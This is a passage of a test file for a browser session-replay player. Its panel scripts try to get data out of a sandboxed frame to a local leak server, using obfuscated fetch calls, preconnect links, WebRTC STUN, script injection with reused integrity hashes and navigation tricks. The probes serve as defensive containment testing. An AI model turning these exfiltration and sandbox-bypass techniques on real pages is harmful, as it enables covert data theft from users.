 *  removes a link after insertion, which is too late for a browser that starts
 *  the hint on insertion. */
function preconnectPanel(leak: LeakServer): PanelManifest {
  return panelFrom(
    "preconnect",
    `registerPanel({ mount() {
    const target = ['ht', 'tp://127.0.0.1:${leak.tcpPort}'].join('');
    const out = {};
    try { document.createElement('link'); out.createElement = 'created'; } catch (e) { out.createElement = 'blocked'; }
    try {
      document.body.insertAdjacentHTML('beforeend',
        '<link rel="preconnect" href="' + target + '"><link rel="dns-prefetch" href="' + target + '">');
      out.markup = 'inserted';
    } catch (e) { out.markup = 'blocked'; }
    Promise.resolve().then(() => {
      out.linksLeft = String(document.querySelectorAll('link').length);
      ${REPORT}
    });
  } });`,
  );
}

/** Every spelling of an element the runtime refuses to create, plus a check that
 *  no realm with an unhardened RTCPeerConnection came out of any of them. */
function guardsPanel(): PanelManifest {
  return panelFrom(
    "guards",
    `registerPanel({ mount() {
    const out = {};
    const HTML = 'http://www.w3.org/1999/xhtml';
    const made = [];
    const step = (name, fn) => {
      try {
        const node = fn();
        if (node && node.localName) made.push(node);
        out[name] = node && node.localName ? 'created' : 'attempted';
      } catch (e) { out[name] = 'blocked'; }
    };
    step('plain', () => document.createElement('iframe'));
    step('upper', () => document.createElement('IFRAME'));
    step('options', () => document.createElement('iframe', {}));
    step('prefixed', () => document.createElementNS(HTML, 'h:iframe'));
    step('link', () => document.createElement('link'));
    step('linkNS', () => document.createElementNS(HTML, 'link'));
    step('object', () => document.createElement('object'));
    step('embed', () => document.createElement('embed'));
    step('base', () => document.createElement('base'));
    step('inTemplate', () => document.createElement('template').content.appendChild(document.createElement('iframe')));
    step('inShadow', () => {
      const host = document.createElement('div');
      const root = host.attachShadow({ mode: 'open' });
      document.body.appendChild(host);
      return root.appendChild(document.createElement('iframe'));
    });
    step('inShadowViaNS', () => {
      const root = document.createElement('div').attachShadow({ mode: 'open' });
      return root.appendChild(document.createElementNS(HTML, 'h:link'));
    });
    step('div', () => document.createElement('div'));
    step('rtc', () => new window['RTC' + 'PeerConnection']());
    out.realms = String(made.filter((n) => n.localName === 'iframe' || n.contentWindow).length);
    ${REPORT}
  } });`,
  );
}

/** The ways a panel with no error path can try to move its frame or open a
 *  window. Each is its own case, so a failure names the form. The http target is
 *  the leak server, and the data: and blob: documents would fetch from it if
 *  they ever loaded. */
const NAVIGATION_FORMS = [
  ["http-href", "location.href set to an http URL"],
  ["http-replace", "location.replace to an http URL"],
  ["data", "location.href set to a data: document that fetches"],
  ["blob", "location.href set to a blob: document that fetches"],
  ["meta-refresh", "a meta refresh element"],
  ["top", "top.location set to an http URL"],
  ["open", "window.open to an http URL"],
  ["anchor", "an anchor with an http href, clicked"],
] as const;

/** What a navigation panel posts to the player page right before it tries to move
 *  its frame. A message outlives the frame. A console line can be lost with it. */
const NAV_ATTEMPT = "nav-attempt";

/** The forms whose refused navigation still opens a connection to the host. */
const HOST_NAME_LEAK_FORMS: ReadonlySet<string> = new Set(["http-href", "http-replace"]);

function navigationPanel(
  leak: LeakServer,
  id: (typeof NAVIGATION_FORMS)[number][0],
): PanelManifest {
  const target = `const target = ${hostile(leak.url)} + '/nav-${id}';`;
  const doc = `const doc = '<scr' + 'ipt>' + 'fe' + 'tch(' + JSON.stringify(target) + ')' + '</scr' + 'ipt>';`;
  const body: Record<(typeof NAVIGATION_FORMS)[number][0], string> = {
    "http-href": "location.href = target;",
    "http-replace": "location.replace(target);",
    data: `${doc} location.href = 'data:text/html,' + encodeURIComponent(doc);`,
    blob: `${doc} location.href = URL.createObjectURL(new Blob([doc], { type: 'text/html' }));`,
    "meta-refresh": `try {
      const m = document.createElement('meta');
      m.setAttribute('http-equiv', 'refresh');
      m.setAttribute('content', '0;url=' + target);
      document.head.appendChild(m);
    } catch (e) {}`,
    top: "try { top.location.href = target; } catch (e) {}",
    open: "try { window.open(target); } catch (e) {}",
    anchor: `try {
      const a = document.createElement('a');
      a.href = target;
      document.body.appendChild(a);
      a.click();
    } catch (e) {}
    try {
      const b = document.createElement('a');
      b.setAttribute('href', target);
      document.body.appendChild(b);
      b.click();
    } catch (e) {}`,
  };
  return panelFrom(
    `nav-${id}`,
    `registerPanel({ mount() { ${target} parent.postMessage("${NAV_ATTEMPT}", "*"); ${body[id]} } });`,
  );
}

/** One script run in two places. In the sandboxed panel frame every step must be
 *  refused. In a plain page with no policy and no hardening, the same steps must
 *  each reach the leak server, which is what makes a zero in the frame mean the
 *  frame held. The script steps are the attack on hash sources: an external
 *  script whose `integrity` is a hash the panel read out of its own policy,
 *  with the data to send in the URL, set by every route a script has. */
function probeScript(leak: LeakServer): string {
  const http = hostile(leak.url);
  return `registerPanel({ mount() {
    const out = {};
    const H = ${http};
    const T = ['ht', 'tp://127.0.0.1:${leak.tcpPort}'].join('');
    const step = (name, fn) => { try { fn(); out[name] = 'attempted'; } catch (e) { out[name] = 'blocked'; } };
    const meta = document.querySelector('meta[http-equiv]');
    const found = meta && /'sha256-([A-Za-z0-9+/=]+)'/.exec(meta.content);
    const integrity = 'sha256-' + (found ? found[1] : 'A'.repeat(43) + '=');
    const external = (name) => H + '/probe-script-' + name + '?data=secret';
    const tag = (name) => '<scr' + 'ipt src="' + external(name) + '" integrity="' + integrity + '"></scr' + 'ipt>';
    step('fetch', () => { window['fe' + 'tch'](H + '/probe-fetch').catch(() => {}); });
    step('preconnect', () => {
      const l = document.createElement('link');
      l.rel = 'preconnect';
      l.href = T;
      document.head.appendChild(l);
    });
    step('webrtc', () => {
      const pc = new window['RTC' + 'PeerConnection']({ iceServers: [{ urls: 'stu' + 'n:127.0.0.1:${leak.udpPort}' }] });
      pc.createDataChannel('x');
      pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {});
    });
    step('scriptCreate', () => {
      const s = document.createElement('script');
      s.src = external('create');
      s.integrity = integrity;
      document.head.appendChild(s);
    });
    step('scriptAttribute', () => {
      const s = document.createElement('script');
      s.setAttribute('src', external('attribute'));
      s.setAttribute('integrity', integrity);
      document.head.appendChild(s);
    });
    step('scriptAttributeNS', () => {
      const s = document.createElement('script');
      s.setAttributeNS(null, 'src', external('attributens'));
      s.setAttributeNS(null, 'integrity', integrity);
      document.head.appendChild(s);
    });
    step('scriptNamedItem', () => {
      const s = document.createElement('script');
      const src = document.createAttribute('src');
      src.value = external('nameditem');
      s.attributes.setNamedItem(src);
      const sum = document.createAttribute('integrity');
      sum.value = integrity;
      s.attributes.setNamedItem(sum);
      document.head.appendChild(s);
    });
    step('scriptToggle', () => {
      const s = document.createElement('script');
      s.toggleAttribute('src', true);
      s.toggleAttribute('integrity', true);
      document.head.appendChild(s);
    });
    step('scriptParseImport', () => {
      const parsed = Document.parseHTMLUnsafe
        ? Document.parseHTMLUnsafe(tag('parse'))
        : new DOMParser().parseFromString(tag('parse'), 'text/html');
      document.head.appendChild(document.importNode(parsed.querySelector('script'), true));
    });
    step('scriptMarkup', () => { document.body.innerHTML = tag('markup'); });
    setTimeout(() => {
      step('scriptWrite', () => { document.write(tag('write')); });
      Promise.reject(new Error(JSON.stringify(out)));
    }, 500);
  } });`;
}

/** The probe in a bare page: no policy, no runtime, `registerPanel` shimmed. */
async function writeHarness(name: string, script: string): Promise<string> {
  const html = [
    '<!doctype html><meta charset="utf-8">',
    "<script>window.registerPanel = function (d) { d.mount(document.body, {}); };</script>",
    `<script>${script}</script>`,
  ].join("\n");
  const out = join(workspace, name);
  await writeFile(out, html, "utf8");
  return pathToFileURL(out).href;
}

/** The tally a reporting panel threw, read out of its tab. */
async function tallyOf(page: Page, id: string): Promise<Record<string, string>> {
  await page.click(`.panel-tab[data-panel-id="${id}"]`);
  await page.waitForSelector(`section[data-panel-id="${id}"][data-failed]`, { timeout: 30_000 });
  const text = await page.locator(`.panel-${id} .panel-empty-hint`).textContent();
  return JSON.parse(text ?? "{}") as Record<string, string>;
}

// The cases that open their own player page and, where they need one, their own
// leak server run side by side: most of their time is a window in which nothing
// may reach that server. The cases that drive a browxai session share one Chrome
// and run alone.
describePlayer("replay player keystone — capture with browxai, review with browxai", () => {
  let captured: Captured;
  let playerUrl: string;

  beforeAll(async () => {
    if (!chromeGate.run) return;
    captured = await captureSession();
    playerUrl = await packPlayer(captured.artifactPath, "session-replay.html");
  }, KEYSTONE_TIMEOUT);

  it(
    "opens from file:// with no server, replays the captured DOM, and lists the real steps",
    async () => {
      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "review", mode: "attached" });
        const nav = await call<{ ok: boolean }>("navigate", { session: "review", url: playerUrl });
        expect(nav.ok).toBe(true);

        // The player reports its own lifecycle on <body>, so readiness is a
        // wait on the DOM rather than a sleep.
        const ready = await call<{ ok: boolean }>("wait_for", {
          session: "review",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });
        expect(ready.ok).toBe(true);

        // The step list is the agent's real timeline, in order, with verdicts.
        const steps = await call<{ ok: boolean; failure?: { actual?: unknown } }>("verify_count", {
          session: "review",
          selector: "#steps li.step",
          n: captured.expectedSteps.length,
        });
        expect(steps.ok).toBe(true);

        const listed = await call<{ ok: boolean; value?: unknown }>("eval_js", {
          session: "review",
          expr: `Array.from(document.querySelectorAll('#steps li.step')).map(li => li.dataset.tool + ':' + li.dataset.ok)`,
        });
        expect(listed.value).toEqual(
          captured.expectedSteps.map((s) => `${s.tool}:${String(s.ok)}`),
        );

        // t=0 is the tab before it navigated, so the replay correctly shows a
        // blank page there. Click the last step to put the playhead after the
        // navigation and the fill.
        const last = captured.expectedSteps.length - 1;
        const jumped = await call<{ ok: boolean }>("click", {
          session: "review",
          selector: `#steps li.step[data-step-index="${last}"]`,
        });
        expect(jumped.ok).toBe(true);

        // The evidence that the DOM replay actually rendered: the fixture's own
        // markup and the value browxai typed, read out of rrweb's replay
        // iframe. A mounted-but-empty stage passes a visibility check and fails
        // this.
        let replayed: { html: string; typed: string | null } = { html: "", typed: null };
        await waitFor(
          async () => {
            const read = await call<{ value?: unknown }>("eval_js", {
              session: "review",
              expr: `(() => {
                const f = document.querySelector('#stage iframe');
                const d = f && f.contentDocument;
                if (!d || !d.body) return { html: "", typed: null };
                const input = d.getElementById('task');
                return { html: d.body.innerHTML, typed: input ? input.value : null };
              })()`,
              timeoutMs: 20_000,
            });
            replayed = read.value as typeof replayed;
            return replayed.html.includes(MARKER);
          },
          { timeoutMs: 30_000, intervalMs: 50, what: "replayed DOM marker" },
        ).catch(() => undefined);
        expect(replayed.html).toContain(MARKER);
        expect(replayed.typed).toBe(TYPED);
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "keeps the open tab, the time and the filters across a reload",
    async () => {
      const { page, done } = await openPlayerPage(playerUrl);
      const view = (): Promise<unknown> =>
        page.evaluate(() => ({
          tab: document.querySelector<HTMLElement>('.panel-tab[aria-selected="true"]')?.dataset
            .panelId,
          t: document.getElementById("clock")?.dataset.t,
          text: document.querySelector<HTMLInputElement>("#console-filter")?.value,
          level: document.querySelector<HTMLSelectElement>("#console-level")?.value,
        }));
      try {
        // Opening the player writes nothing.
        expect(page.url()).toBe(playerUrl);
        await page.locator("#steps li.step").last().click();
        const t = await page.locator("#clock").getAttribute("data-t");
        await page.click('.panel-tab[data-panel-id="console"]');
        await page.fill("#console-filter", "fixture");
        await page.selectOption("#console-level", "error");
        const wanted = { tab: "console", t, text: "fixture", level: "error" };
        expect(await view()).toEqual(wanted);
        await page.waitForURL((url) => url.hash.includes("level=error"));
        expect(page.url()).not.toContain("fixture");
        await page.reload();
        await page.waitForSelector('body[data-player-state="ready"]', { timeout: 30_000 });
        expect(await view()).toEqual(wanted);
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "keeps the speed and Skip idle across a reload",
    async () => {
      const { page, done } = await openPlayerPage(playerUrl);
      try {
        await page.selectOption("#speed", "4");
        await page.check("#skip-idle");
        await page.waitForURL((url) => url.hash.includes("idle=skip"));
        await page.reload();
        await page.waitForSelector('body[data-player-state="ready"]', { timeout: 30_000 });
        expect(await page.locator("#speed").inputValue()).toBe("4");
        expect(await page.locator("#skip-idle").isChecked()).toBe(true);
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "starts over when Play is pressed after the replay finished",
    async () => {
      const { page, done } = await openPlayerPage(playerUrl);
      const time = async (): Promise<number> =>
        Number(await page.locator("#clock").getAttribute("data-t"));
      const button = page.locator("#play-pause");
      // The page is recorded from its navigation on, so playback starts there and
      // not at 0. That can be past the middle of the timeline.
      const log = await readFile(join(workspace, "replay", "events.jsonl"), "utf8");
      const start = Math.min(
        ...log
          .split("\n")
          .filter((line) => line !== "")
          .map((line) => JSON.parse(line) as { t: number; type: string })
          .filter((e) => e.type === "dom/rrweb")
          .map((e) => e.t),
      );
      try {
        await page.selectOption("#speed", "8");
        await page.check("#skip-idle");
        await button.click();
        await waitFor(async () => (await button.textContent()) === "Play", {
          timeoutMs: 60_000,
          what: "playback to finish",
        });
        const end = await time();
        expect(end).toBeGreaterThan(start);
        await page.selectOption("#speed", "0.5");
        await button.click();
        await waitFor(async () => (await time()) < (start + end) / 2, {
          timeoutMs: 10_000,
          what: "the playhead back near the start",
        });
        expect(await button.textContent()).toBe("Pause");
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "shows the artifact picked last, even when an earlier one finishes reading later",
    leakCase(async (leak) => {
      const { page, done } = await openPlayerPage(playerUrl);
      try {
        const steps = await page.locator("#steps li.step").count();
        const slow = await remoteAssetsArtifact(leak, "remote-assets-slow");
        // Hold the first read until the second pick has had time to mount.
        await page.evaluate(() => {
          const read = Object.getOwnPropertyDescriptor(Blob.prototype, "arrayBuffer")!
            .value as () => Promise<ArrayBuffer>;
          let first = true;
          Blob.prototype.arrayBuffer = async function (this: Blob) {
            const held = first;
            first = false;
            const bytes = await read.call(this);
            if (held) await new Promise((resolve) => setTimeout(resolve, 2_000));
            return bytes;
          };
        });
        await page.setInputFiles("#file-picker", slow);
        await page.setInputFiles("#file-picker", captured.artifactPath);
        // Observation window: the held read resolves inside it and must change nothing.
        await page.waitForTimeout(4_000);
        expect(await page.locator("#steps li.step").count()).toBe(steps);
        expect(await page.locator("body").getAttribute("data-player-state")).toBe("ready");
      } finally {
        await done();
      }
    }),
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "works from the keyboard: the strip, the step list and the tabs",
    async () => {
      const { page, done } = await openPlayerPage(playerUrl);
      const active = (): Promise<string | undefined> =>
        page.evaluate(() => {
          const el = document.activeElement as HTMLElement | null;
          return el?.dataset.panelId ?? el?.closest<HTMLElement>("li.step")?.dataset.stepIndex;
        });
      try {
        const strip = page.locator("#strip");
        await strip.focus();
        await page.keyboard.press("End");
        expect(await strip.getAttribute("aria-valuenow")).toBe(
          await strip.getAttribute("aria-valuemax"),
        );
        // The recording focused a field and a button. The strip keeps the focus.
        expect(await page.evaluate(() => document.activeElement?.id)).toBe("strip");
        await page.keyboard.press("Home");
        expect(await strip.getAttribute("aria-valuenow")).toBe("0");

        await page.locator(".step-row").first().focus();
        await page.keyboard.press("ArrowDown");
        expect(await active()).toBe("1");
        await page.keyboard.press("Enter");
        expect(await page.locator("#step-detail").getAttribute("data-step-index")).toBe("1");
        expect(await active()).toBe("1");

        await page.locator('.panel-tab[data-panel-id="network"]').focus();
        await page.keyboard.press("ArrowRight");
        expect(await active()).toBe("ws");
        expect(await page.locator(".panel-ws").isVisible()).toBe(true);
        expect(await page.locator(".panel-network").isVisible()).toBe(false);
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "keeps the keyboard in the player when the recorded page opens a modal dialog",
    async () => {
      const url = await packPlayer(await modalDialogArtifact(), "modal-dialog.html");
      const { page, done } = await openPlayerPage(url);
      const focused = (): Promise<string | undefined> =>
        page.evaluate(() => document.activeElement?.id);
      try {
        const strip = page.locator("#strip");
        await strip.focus();
        await page.keyboard.press("End");
        // Drawn as it was recorded, in the top layer.
        await page.frameLocator("#stage iframe").locator("dialog:modal").waitFor();
        expect(await focused()).toBe("strip");
        await page.keyboard.press("Home");
        expect(await strip.getAttribute("aria-valuenow")).toBe("0");
        expect(await focused()).toBe("strip");
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "opens a second artifact in the same page with one stage, one set of tabs and live controls",
    leakCase(async (leak) => {
      const { page, done } = await openPlayerPage(playerUrl);
      try {
        await page.setInputFiles(
          "#file-picker",
          await remoteAssetsArtifact(leak, "remote-assets-second"),
        );
        await waitFor(async () => (await page.locator("#steps li.step").count()) === 1, {
          timeoutMs: 20_000,
          what: "the second artifact's step list",
        });
        await page.waitForSelector('body[data-player-state="ready"]', { timeout: 30_000 });
        expect(await page.locator("#stage iframe").count()).toBe(1);
        expect(await page.locator("#panel-tabs .panel-tab").count()).toBe(5);

        // One click, one toggle: the controls are not wired once per artifact.
        const label = await page.evaluate(() => {
          const button = document.getElementById("play-pause");
          button?.click();
          return button?.textContent;
        });
        expect(label).toBe("Pause");

        // A file that does not open leaves this replay as it is.
        await page.setInputFiles("#file-picker", {
          name: "broken.browx",
          mimeType: "application/zip",
          buffer: Buffer.from("not a zip"),
        });
        await page.waitForSelector(".banner-notice", { timeout: 10_000 });
        expect(await page.locator("body").getAttribute("data-player-state")).toBe("ready");
        expect(await page.locator("#steps li.step").count()).toBe(1);
      } finally {
        await done();
      }
    }),
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "opens a recording full of remote URLs and contacts none of them",
    leakCase(async (leak) => {
      const url = await packPlayer(
        await remoteAssetsArtifact(leak, "remote-assets"),
        "remote-assets.html",
      );
      const { page, done } = await openPlayerPage(url);
      try {
        await page.locator("#steps li.step").first().click();
        // The page was rebuilt, the later node included, so the URLs were live.
        const replayed = page.frameLocator("#stage iframe");
        await replayed.locator("#added").waitFor({ state: "attached", timeout: 30_000 });
        expect(await replayed.locator("#recorded").textContent()).toBe(MARKER);
        expect(await replayed.locator("#added").getAttribute("src")).toBe(
          `${leak.url}/recorded/added.png`,
        );
        await expectNoLeak(leak);
      } finally {
        await done();
      }
    }),
    KEYSTONE_TIMEOUT,
  );

  it(
    "jumps to the first failed assertion and shows what it compared",
    async () => {
      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "failure", mode: "attached" });
        await call("navigate", { session: "failure", url: playerUrl });
        await call("wait_for", {
          session: "failure",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });

        const enabled = await call<{ ok: boolean }>("verify_attribute", {
          session: "failure",
          selector: "#jump-failure",
          attr: "data-failure-step",
          value: String(captured.failingStepIndex),
        });
        expect(enabled.ok).toBe(true);

        const clicked = await call<{ ok: boolean }>("click", {
          session: "failure",
          selector: "#jump-failure",
        });
        expect(clicked.ok).toBe(true);

        const selected = await call<{ ok: boolean }>("verify_attribute", {
          session: "failure",
          selector: "#step-detail",
          attr: "data-step-index",
          value: String(captured.failingStepIndex),
        });
        expect(selected.ok).toBe(true);

        const highlighted = await call<{ ok: boolean }>("verify_count", {
          session: "failure",
          selector: "#steps li.step.is-current",
          n: 1,
        });
        expect(highlighted.ok).toBe(true);

        // The failure opens on the page the step left behind, and Before shows
        // the page it found, still on the same step.
        const sides = `(() => {
          const pane = document.getElementById('step-detail');
          const [before, after] = pane.querySelectorAll('.detail-side');
          return {
            step: pane.dataset.stepIndex,
            pressed: [before, after].map(b => b.getAttribute('aria-pressed')),
          };
        })()`;
        const at = async (): Promise<unknown> =>
          (await call<{ value?: unknown }>("eval_js", { session: "failure", expr: sides })).value;
        const step = String(captured.failingStepIndex);
        expect(await at()).toMatchObject({ step, pressed: [expect.any(String), "true"] });
        await call("click", { session: "failure", selector: '.detail-side[data-at="before"]' });
        expect(await at()).toMatchObject({ step, pressed: ["true", expect.any(String)] });

        // The playhead moved off zero: the DOM replay really seeked.
        const clock = await call<{ ok: boolean; value?: unknown }>("eval_js", {
          session: "failure",
          expr: `Number(document.getElementById('clock').dataset.t)`,
        });
        expect(Number(clock.value)).toBeGreaterThan(0);
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it(
    "renders the four panels over the same log, synced to the playhead",
    async () => {
      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      const read = async (expr: string): Promise<unknown> =>
        (await call<{ value?: unknown }>("eval_js", { session: "panels", expr })).value;
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "panels", mode: "attached" });
        await call("navigate", { session: "panels", url: playerUrl });
        await call("wait_for", {
          session: "panels",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });

        // Every panel mounts, whether or not the log carries its event types.
        const tabs = await call<{ ok: boolean }>("verify_count", {
          session: "panels",
          selector: "#panel-tabs .panel-tab",
          n: 5,
        });
        expect(tabs.ok).toBe(true);

        // At t=0 nothing had happened yet, so the panel is an empty state.
        expect(
          await read(`document.querySelector('.panel-network .panel-empty') ? 'empty' : 'rows'`),
        ).toBe("empty");

        // Put the playhead past everything the sources recorded.
        const last = captured.expectedSteps.length - 1;
        await call("click", {
          session: "panels",
          selector: `#steps li.step[data-step-index="${last}"]`,
        });

        // The three states a request can be in at a point on the timeline. The
        // POST never got a response in the log, so it is still in flight.
        expect(
          await read(`Array.from(
            document.querySelectorAll('.panel-network .prow-net:not(.prow-head)')
          ).map(r => r.dataset.state + ':' + r.querySelector('.pcell-method').textContent)`),
        ).toEqual(["ok:GET", "pending:POST", "failed:GET"]);

        // The redacted content-length renders as the marker: never blank, never
        // the literal object.
        expect(
          await read(`Array.from(
            document.querySelectorAll('.panel-network .pcell[data-redacted]')
          ).map(n => n.textContent)`),
        ).toEqual(["[redacted: header]"]);

        await call("click", { session: "panels", selector: '.panel-tab[data-panel-id="ws"]' });
        expect(
          await read(`(() => {
            const head = document.querySelector('.panel-ws .prow-ws-head:not(.prow-head)');
            const frame = document.querySelector('.panel-ws .prow-ws-frame');
            return {
              state: head.dataset.state,
              close: head.querySelector('.pcell-state').textContent,
              dir: frame.dataset.dir,
              frame: frame.querySelector('.pcell-frame').textContent,
            };
          })()`),
        ).toEqual({
          state: "closed",
          close: "closed: 1001 going away",
          dir: "recv",
          frame: "[redacted: body-rule]",
        });

        await call("click", { session: "panels", selector: '.panel-tab[data-panel-id="console"]' });
        expect(
          await read(`Array.from(
            document.querySelectorAll('.panel-console .prow-console:not(.prow-head)')
          ).map(r => r.dataset.source + ':' + r.dataset.level)`),
        ).toEqual(["console:warn", "page:error"]);

        // The level filter is the panel's own state, not the playhead's.
        await call("select", { session: "panels", selector: "#console-level", values: ["error"] });
        expect(
          await read(
            `document.querySelectorAll('.panel-console .prow-console:not(.prow-head)').length`,
          ),
        ).toBe(1);

        await call("click", {
          session: "panels",
          selector: '.panel-tab[data-panel-id="coverage"]',
        });
        expect(
          await read(`Array.from(document.querySelectorAll('.panel-coverage .cov-group'))
            .map(g => g.dataset.label + ':' + g.dataset.unclosed)`),
        ).toEqual(["AC-SAVE:false", "AC-UNFINISHED:true"]);
        // An unclosed span is a real signal, and it says the word.
        expect(await read(`document.querySelector('[data-badge="unclosed"]').textContent`)).toBe(
          "unclosed",
        );
        expect(
          await read(
            `document.querySelectorAll('.cov-group[data-label="AC-SAVE"] .prow-cov-step').length`,
          ),
        ).toBe(captured.expectedSteps.length);

        // A row click seeks the timeline to that event.
        await call("click", { session: "panels", selector: '.panel-tab[data-panel-id="network"]' });
        expect(
          await read(`(() => {
            const row = document.querySelector('.panel-network .prow-net:not(.prow-head)');
            const at = row.dataset.t;
            row.click();
            return at === document.getElementById('clock').dataset.t;
          })()`),
        ).toBe(true);
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it(
    "filters the network panel, opens a request's masked details, and seeks to it",
    async () => {
      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      const read = async (expr: string): Promise<unknown> =>
        (await call<{ value?: unknown }>("eval_js", { session: "net-details", expr })).value;
      const setFilter = (selector: string, value: string): Promise<unknown> =>
        read(`(() => {
          const input = document.querySelector(${JSON.stringify(selector)});
          input.value = ${JSON.stringify(value)};
          input.dispatchEvent(new Event('input', { bubbles: true }));
          return input.value;
        })()`);
      const ids = `Array.from(
        document.querySelectorAll('.panel-network .prow-net:not(.prow-head)')
      ).map(r => r.dataset.requestId)`;
      const section = (id: string): string =>
        `document.querySelector('.panel-network .panel-detail [data-section="${id}"]').textContent`;
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "net-details", mode: "attached" });
        await call("navigate", { session: "net-details", url: playerUrl });
        await call("wait_for", {
          session: "net-details",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });
        const last = captured.expectedSteps.length - 1;
        await call("click", {
          session: "net-details",
          selector: `#steps li.step[data-step-index="${last}"]`,
        });
        expect(await read(ids)).toEqual(["r1", "r2", "r3"]);

        // Text filter: over what a row shows, with a count that says what it did.
        await setFilter("#network-filter", "SLOW");
        expect(await read(ids)).toEqual(["r2"]);
        expect(
          await read(`document.querySelector('.panel-network .panel-status').textContent`),
        ).toBe("1 of 3 requests match");
        await setFilter("#network-filter", "no-such-request-anywhere");
        expect(await read(ids)).toEqual([]);
        expect(
          await read(`document.querySelector('.panel-network .panel-empty-text').textContent`),
        ).toContain("No request matches");
        // The registered secret was never stored, so a filter cannot find it.
        await setFilter("#network-filter", SECRET);
        expect(await read(ids)).toEqual([]);
        // Archived URLs drop their query string, so the alias is no longer in r1's
        // URL. It is still in r1's masked request headers (checked below).
        await setFilter("#network-filter", SECRET_ALIAS);
        expect(await read(ids)).toEqual([]);
        await setFilter("#network-filter", "");
        expect(await read(ids)).toEqual(["r1", "r2", "r3"]);

        // Status filter: the class a row is in at the playhead.
        await call("select", {
          session: "net-details",
          selector: "#network-status",
          values: ["failed"],
        });
        expect(await read(ids)).toEqual(["r3"]);
        await call("select", {
          session: "net-details",
          selector: "#network-status",
          values: ["pending"],
        });
        expect(await read(ids)).toEqual(["r2"]);
        await call("select", {
          session: "net-details",
          selector: "#network-status",
          values: ["all"],
        });
        expect(await read(ids)).toEqual(["r1", "r2", "r3"]);

        // The pane starts empty and reserves its place.
        expect(
          await read(`document.querySelector('.panel-network .panel-detail').dataset.state`),
        ).toBe("empty");

        // The POST: this tier records no request body, and it never got a response.
        const t2 = await read(`(() => {
          const row = document.querySelector('.panel-network .prow-net[data-request-id="r2"]');
          const at = row.dataset.t;
          row.click();
          return { at, clock: document.getElementById('clock').dataset.t };
        })()`);
        expect((t2 as { at: string; clock: string }).clock).toBe((t2 as { at: string }).at);
        expect(await read(section("request-body"))).toContain("Not captured at this tier");
        expect(await read(section("response-headers"))).toContain("No response recorded.");
        expect(
          await read(
            `document.querySelector('.panel-network .prow-net[data-request-id="r2"]').getAttribute('aria-pressed')`,
          ),
        ).toBe("true");

        // The GET: a dropped header shows its marker, a registered secret its alias.
        await read(`(() => {
          document.querySelector('.panel-network .prow-net[data-request-id="r1"]').click();
          return true;
        })()`);
        const requestHeaders = (await read(section("request-headers"))) as string;
        expect(requestHeaders).toContain("authorization");
        expect(requestHeaders).toContain("[redacted: header]");
        expect(requestHeaders).toContain(SECRET_ALIAS);
        expect(await read(section("response-headers"))).toContain("[redacted: header]");
        // The tier this artifact was captured at records no bodies, and the pane says so.
        expect(await read(section("response-body"))).toContain("Not captured at this tier");
        expect(
          await read(`document.querySelector('.panel-network .panel-detail h2').textContent`),
        ).toContain("GET");

        // Selection survives the seek it caused, and the playhead's row is marked.
        expect(
          await read(`(() => {
            const rows = Array.from(
              document.querySelectorAll('.panel-network .prow-net:not(.prow-head)')
            );
            const current = rows.filter(r => r.dataset.current === 'true');
            return {
              pressed: rows.filter(r => r.getAttribute('aria-pressed') === 'true').map(r => r.dataset.requestId),
              currentCount: current.length,
              currentIsLast: current[0] === rows[rows.length - 1],
              ariaCurrent: current[0].getAttribute('aria-current'),
            };
          })()`),
        ).toEqual({ pressed: ["r1"], currentCount: 1, currentIsLast: true, ariaCurrent: "true" });

        // Nothing in the page, attributes included, carries the secret.
        expect(
          await read(`document.documentElement.outerHTML.includes(${JSON.stringify(SECRET)})`),
        ).toBe(false);
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it(
    "filters the console panel, opens a message's masked details, and seeks to it",
    async () => {
      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      const read = async (expr: string): Promise<unknown> =>
        (await call<{ value?: unknown }>("eval_js", { session: "console-details", expr })).value;
      const setFilter = (value: string): Promise<unknown> =>
        read(`(() => {
          const input = document.querySelector('#console-filter');
          input.value = ${JSON.stringify(value)};
          input.dispatchEvent(new Event('input', { bubbles: true }));
          return input.value;
        })()`);
      const rows = `Array.from(
        document.querySelectorAll('.panel-console .prow-console:not(.prow-head)')
      ).map(r => r.dataset.source + ':' + r.dataset.level)`;
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "console-details", mode: "attached" });
        await call("navigate", { session: "console-details", url: playerUrl });
        await call("wait_for", {
          session: "console-details",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });
        const last = captured.expectedSteps.length - 1;
